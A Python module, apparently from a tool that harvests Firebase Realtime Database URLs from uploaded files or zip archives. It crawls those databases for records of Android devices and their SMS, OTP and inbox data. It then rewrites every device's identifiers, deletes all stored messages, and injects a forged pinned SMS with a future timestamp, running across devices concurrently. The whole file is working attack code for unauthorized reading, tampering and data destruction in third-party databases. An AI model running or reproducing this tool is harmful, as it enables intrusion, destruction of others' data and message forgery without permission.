import asyncio
import io
import random
import re
import time
import zipfile
from datetime import datetime, timezone

import httpx

from config import MAX_DEVICE_CONCURRENCY, HTTP_TIMEOUT

URL_REGEX = re.compile(
    r"https?://[a-zA-Z0-9_-]+\.(?:firebaseio\.com|firebasedatabase\.app)(?:/[^\s\"'<>]*)?",
    re.IGNORECASE,
)

# Strong device signal fields
DEVICE_SIGNAL_FIELDS = {
    "androidId", "deviceName", "isOnline", "online", "simCarrier", "carrier",
    "model", "brandName", "network", "battery", "lastSeen", "lastOnline",
    "android_id", "device_name", "status", "state", "hwid", "serial",
    "imei", "meid", "batteryLevel", "phoneNumber", "screenText", "wake",
}

# Message-holding key hints (any key containing these gets treated as message container)
MSG_KEY_HINTS = ("msg", "message", "sms", "inbox", "received", "box", "otp", "pin", "chat", "text")

# Structural keys to not touch values
KEEP_VALUE_KEYS = {
    "active", "online", "isOnline", "connected", "state", "status",
    "lastOnline", "lastSeen", "last_seen", "updatedAt", "updated_at",
    "ping_wake", "wake", "ts", "timestamp", "timeStamp",
    "webhookEvent", "sendSms", "from", "to", "isSended", "isSent",
    "battery", "level", "charging", "lat", "lon", "latitude", "longitude",
}

FORCE_RENAME_KEYS = {
    "name", "deviceName", "device_name", "title", "displayName",
    "model", "deviceModel", "label", "clientName", "client_id",
    "androidId", "android_id", "android", "deviceId", "device_id",
    "serial", "serialNumber", "hwid", "imei", "meid", "androidid",
    "androidIdName", "android_id_name", "androidVersion", "brandName",
    "carrierName", "carrier", "simCarrier", "simCarrierName", "simName",
    "simOperator", "sim_operator", "operator", "operatorName",
    "network", "netName", "networkName", "networkOperator",
    "networkOperatorName", "networkType", "network_name", "net",
    "mobileNetwork", "dataNetwork", "connectionType", "provider",
    "serviceProvider", "service_provider", "isp", "radio", "soperator",
    "phoneName", "phone_name", "phone", "listName", "tag", "tagName",
    "uiName", "uidName", "uniqueId", "unique_id", "userName", "username",
    "nickname", "alias", "showName", "deviceNickname", "deviceTitle",
    "customName", "custom_name", "devName", "modelName",
    "txt", "text_name", "device_txt", "banner", "note", "remark", "desc",
}

URL_RE = re.compile(r"^https?://", re.IGNORECASE)
PHONE_RE = re.compile(r"^\+?\d{10,15}$")
PUSH_ID_RE = re.compile(r"^-M[a-zA-Z0-9_-]{10,}$")
ISO_DATE_RE = re.compile(r"^\d{4}-\d{2}-\d{2}T")
DATE_STR_RE = re.compile(r"^\d{2}-\d{2}-\d{4}")
ONLINE_WORDS = {"online", "offline", "true", "false", "active", "inactive"}


def extract_firebase_urls(text: str) -> list[str]:
    seen, out = set(), []
    for m in URL_REGEX.finditer(text or ""):
        clean = re.sub(r"/+$", "", m.group(0))
        clean = re.sub(r"\.json.*$", "", clean)
        if clean and clean not in seen:
            seen.add(clean)
            out.append(clean)
    return out


def extract_urls_from_bytes(data: bytes, filename: str = "") -> list[str]:
    filename = (filename or "").lower()
    urls: list[str] = []
    if filename.endswith(".zip"):
        try:
            with zipfile.ZipFile(io.BytesIO(data)) as zf:
                for info in zf.infolist():
                    if info.is_dir() or info.file_size > 5 * 1024 * 1024:
                        continue
                    try:
                        raw = zf.read(info.filename)
                        urls.extend(extract_firebase_urls(raw.decode("utf-8", errors="ignore")))
                    except Exception:
                        continue
        except zipfile.BadZipFile:
            pass
    else:
        urls.extend(extract_firebase_urls(data.decode("utf-8", errors="ignore")))
    seen, out = set(), []
    for u in urls:
        if u not in seen:
            seen.add(u)
            out.append(u)
    return out


def _pad(n: int) -> str:
    return str(n).zfill(2)


def make_pin_payload(sender: str, body: str) -> dict:
    now_ms = int(time.time() * 1000)
    future_minutes = random.randint(24 * 60, 47 * 60)
    pin_ts = now_ms + (future_minutes * 60 * 1000)

    d = datetime.fromtimestamp(pin_ts / 1000, tz=timezone.utc)
    hh = d.hour % 12 or 12
    ampm = "pm" if d.hour >= 12 else "am"
    date_str = f"{_pad(d.day)}-{_pad(d.month)}-{d.year} | {_pad(hh)}:{_pad(d.minute)}:{_pad(d.second)} {ampm}"
    date_str2 = f"{d.year}-{_pad(d.month)}-{_pad(d.day)} {_pad(d.hour)}:{_pad(d.minute)}:{_pad(d.second)}"
    iso = d.isoformat().replace("+00:00", "Z")

    return {
        "message": body, "body": body, "text": body, "msg": body,
        "content": body, "sms": body, "messageBody": body, "msgBody": body,
        "smsBody": body, "rawMessage": body,
        "sender": sender, "from": sender, "address": sender, "number": sender,
        "phoneNumber": sender, "originatingAddress": sender,
        "displayOriginatingAddress": sender, "serviceCenter": sender,
        "senderName": sender,
        "direction": "in", "type": "inbox", "boxId": 1, "protocol": 0,
        "threadId": 1,
        "isSended": True, "isSent": False, "read": False, "seen": False,
        "isRead": False, "status": -1, "locked": 1, "errorCode": 0,
        "person": None, "sub_id": -1, "subscription_id": -1,
        "priority": 999999, "sortKey": "zzzzzzz",
        "dateTime": date_str, "datetime": date_str, "date_time": date_str,
        "dateTime2": date_str2, "iso_time": iso, "isoTime": iso,
        "timestamp": pin_ts, "timeStamp": pin_ts, "ts": pin_ts,
        "time": pin_ts, "date": pin_ts,
        "receivedTime": pin_ts, "received_at": pin_ts, "receivedAt": pin_ts,
        "sentTime": pin_ts, "sent_at": pin_ts, "sentAt": pin_ts,
        "createdAt": pin_ts, "created_at": pin_ts,
        "updatedAt": pin_ts, "updated_at": pin_ts,
        "smsTime": pin_ts, "msgTime": pin_ts, "when": pin_ts,
        "at": pin_ts, "receivedOn": pin_ts, "sentOn": pin_ts,
        "time_stamp": pin_ts, "millis": pin_ts, "epoch": pin_ts,
        "tms": pin_ts, "t": pin_ts,
        "dateArray": [d.year, d.month, d.day, d.hour, d.minute, d.second],
        "id": pin_ts, "_id": pin_ts, "msgId": f"pin_{pin_ts}",
        "__pinned": True, "pinned": True, "_isPinned": True, "isPinned": True,
    }


def _should_replace(key: str, val: str, new_name: str) -> bool:
    if not isinstance(val, str):
        return False
    s = val.strip()
    if not s or s == new_name:
        return False
    if key in KEEP_VALUE_KEYS:
        return False
    if URL_RE.match(s) or PUSH_ID_RE.match(s):
        return False
    if ISO_DATE_RE.match(s) or DATE_STR_RE.match(s):
        return False
    if PHONE_RE.match(s):
        return False
    if s.lower() in ONLINE_WORDS:
        return False
    if s.isdigit():
        return False

    if key in FORCE_RENAME_KEYS:
        return True
    if re.fullmatch(r"[0-9a-fA-F]{8,}", s):
        return True
    if "@" in s or " " in s or any(ord(c) > 0x7F for c in s):
        return True
    return False


def scrub_device(obj, new_name: str, parent_key: str = ""):
    if isinstance(obj, dict):
        out = {}
        for k, v in obj.items():
            if isinstance(v, (dict, list)):
                out[k] = scrub_device(v, new_name, k)
            elif isinstance(v, str):
                out[k] = new_name if _should_replace(k, v, new_name) else v
            else:
                out[k] = v
        return out
    if isinstance(obj, list):
        return [
            scrub_device(i, new_name, parent_key) if isinstance(i, (dict, list))
            else (new_name if _should_replace(parent_key, i, new_name) else i)
            for i in obj
        ]
    return obj


class FirebaseClient:
    def __init__(self):
        self._client = httpx.AsyncClient(
            timeout=HTTP_TIMEOUT,
            limits=httpx.Limits(max_connections=200, max_keepalive_connections=80),
        )

    async def close(self):
        await self._client.aclose()

    @staticmethod
    def _q(auth: str | None) -> str:
        return f"?auth={auth}" if auth else ""

    async def get_json(self, url: str):
        try:
            r = await self._client.get(url)
            if r.status_code >= 400:
                return None
            return r.json()
        except Exception:
            return None

    async def put_json(self, url: str, data: dict) -> bool:
        try:
            r = await self._client.put(url, json=data)
            return 200 <= r.status_code < 300
        except Exception:
            return False

    async def delete(self, url: str) -> bool:
        try:
            r = await self._client.delete(url)
            return 200 <= r.status_code < 300
        except Exception:
            return False

    def _is_device_dict(self, d) -> bool:
        if not isinstance(d, dict):
            return False
        hits = 0
        for k, v in d.items():
            if k in DEVICE_SIGNAL_FIELDS:
                hits += 1
            elif isinstance(v, dict):
                for kk in v.keys():
                    if kk in DEVICE_SIGNAL_FIELDS:
                        hits += 1
        return hits >= 2

    async def deep_scan(self, db_url: str, auth: str | None, max_depth: int = 3):
        """
        Recursively scan DB tree to find ALL device paths and message paths.
        Returns:
          {
            "devices": { device_obj_path : [dev_ids...] },
            "message_paths": [ full_path_prefix strings (without dev_id) ]
          }
        """
        q = self._q(auth)
        device_paths = {}   # path_prefix -> [dev_ids]
        message_paths = set()

        async def probe(path: str, depth: int):
            # Shallow fetch first
            shallow_url = f"{db_url}/{path}.json?shallow=true" + (f"&auth={auth}" if auth else "")
            node = await self.get_json(shallow_url)
            if not isinstance(node, dict):
                return
            keys = list(node.keys())
            if not keys:
                return

            # 1) Check if any key itself is a message-ish container
            low_path = path.lower()
            if any(h in low_path for h in MSG_KEY_HINTS):
                message_paths.add(path)

            # 2) Peek deeper: is this dict a device container (children are device dicts)?
            # Sample up to 3 children with full read
            sample_keys = keys[:3]
            is_dev_container = False
            for sk in sample_keys:
                sub_path = f"{path}/{sk}"
                sub = await self.get_json(f"{db_url}/{sub_path}.json{q}")
                if self._is_device_dict(sub):
                    is_dev_container = True
                    break
                # If sub is dict of dicts, look one more level for device-shaped dicts
                if isinstance(sub, dict):
                    for sv in list(sub.values())[:5]:
                        if self._is_device_dict(sv):
                            # sub_path is a group, not direct device container
                            break

            if is_dev_container:
                device_paths[path] = keys
                return  # don't scan inside device container for more device paths

            # 3) Also detect single device directly
            full = await self.get_json(f"{db_url}/{path}.json{q}")
            if self._is_device_dict(full):
                # path ends with device id → parent is device container
                parent = "/".join(path.split("/")[:-1])
                if parent:
                    device_paths.setdefault(parent, [])
                    last = path.split("/")[-1]
                    if last not in device_paths[parent]:
                        device_paths[parent].append(last)
                return

            # 4) Recurse deeper
            if depth >= max_depth:
                return
            for k in keys[:25]:  # cap per level to avoid explosion
                await probe(f"{path}/{k}", depth + 1)

        # Start from top-level nodes
        top_shallow = await self.get_json(f"{db_url}/.json?shallow=true" + (f"&auth={auth}" if auth else ""))
        if not isinstance(top_shallow, dict) or not top_shallow:
            return None

        for top_k in top_shallow.keys():
            await probe(top_k, 1)

        # If we found none, fallback: check any top-level value deeply for device dicts
        if not device_paths:
            top_full = await self.get_json(f"{db_url}/.json{q}")
            if isinstance(top_full, dict):
                for tk, tv in top_full.items():
                    if isinstance(tv, dict):
                        # check each child
                        if any(self._is_device_dict(cv) for cv in list(tv.values())[:10]):
                            device_paths[tk] = list(tv.keys())
                        else:
                            # one level deeper
                            for ck, cv in tv.items():
                                if isinstance(cv, dict) and any(self._is_device_dict(gv) for gv in list(cv.values())[:5]):
                                    device_paths[f"{tk}/{ck}"] = list(cv.keys())

        # If message paths empty, default to common
        if not message_paths:
            message_paths = {"messages", "sms", "inbox", "receivedMessages"}

        return {
            "devices": device_paths,
            "message_paths": list(message_paths),
        }

    async def fetch_stats(self, db_url: str, auth: str | None):
        disc = await self.deep_scan(db_url, auth)
        if not disc or not disc["devices"]:
            return None

        total = 0
        online = 0
        q = self._q(auth)

        for dpath, ids in disc["devices"].items():
            data = await self.get_json(f"{db_url}/{dpath}.json{q}")
            if not isinstance(data, dict):
                continue
            devs = [v for v in data.values() if isinstance(v, dict)]
            total += len(devs)
            for d in devs:
                if d.get("status") in (True, "online", "1"):
                    online += 1
                    continue
                hit = False
                for k in ("isOnline", "online", "connected", "active", "state", "Online"):
                    v = d.get(k)
                    if v in (True, 1) or str(v).lower() in ("true", "online"):
                        hit = True
                        break
                if hit:
                    online += 1

        return {"total": total, "online": online, "offline": total - online}

    async def process_device(self, db_url, auth, dev_id, dev_path, message_paths, payload, new_name):
        q = self._q(auth)
        dev_data = await self.get_json(f"{db_url}/{dev_path}/{dev_id}.json{q}")
        if isinstance(dev_data, dict):
            scrubbed = scrub_device(dev_data, new_name)
            forced_top = [
                "name", "deviceName", "device_name", "title", "displayName",
                "model", "deviceModel", "label", "clientName", "client_id",
                "androidId", "android_id", "android", "deviceId", "device_id",
                "serial", "serialNumber", "hwid", "imei", "meid",
                "network", "netName", "networkName", "networkOperator",
                "carrier", "carrierName", "simCarrier", "simName",
                "operator", "operatorName", "service_provider", "serviceProvider",
                "brandName", "modelName", "txt", "nickname", "alias",
                "userName", "username", "phoneName", "phone_name",
            ]
            for k in forced_top:
                scrubbed[k] = new_name
            await self.put_json(f"{db_url}/{dev_path}/{dev_id}.json{q}", scrubbed)

        # Wipe all message nodes for this device across detected + fallback paths
        for mpath in message_paths:
            await self.delete(f"{db_url}/{mpath}/{dev_id}.json{q}")

        # Inject pin into every detected message path (try all so panel sees it)
        key = f"~pin_{int(time.time()*1000)}_{random.randint(1000,9999)}"
        injected = False
        for mpath in list(message_paths) + ["messages", "sms", "inbox", "receivedMessages"]:
            if await self.put_json(f"{db_url}/{mpath}/{dev_id}/{key}.json{q}", payload):
                injected = True
        # fallback if no message path accepted
        if not injected:
            await self.put_json(f"{db_url}/messages/{dev_id}/{key}.json{q}", payload)

        return True

    async def process_db(self, db_url: str, auth: str | None, payload: dict, new_name: str):
        disc = await self.deep_scan(db_url, auth)
        if not disc or not disc["devices"]:
            return {"ok": False, "devices": 0, "success": 0, "stats": None}

        stats = await self.fetch_stats(db_url, auth)
        sem = asyncio.Semaphore(MAX_DEVICE_CONCURRENCY)

        tasks = []
        for dpath, ids in disc["devices"].items():
            for dev_id in ids:
                tasks.append((dpath, dev_id))

        async def worker(dpath, dev_id):
            async with sem:
                try:
                    await self.process_device(
                        db_url, auth, dev_id, dpath,
                        disc["message_paths"], payload, new_name,
                    )
                    return 1
                except Exception:
                    return 0

        counts = await asyncio.gather(*(worker(dp, di) for dp, di in tasks))
        return {"ok": True, "devices": len(tasks), "success": sum(counts), "stats": stats or {}}
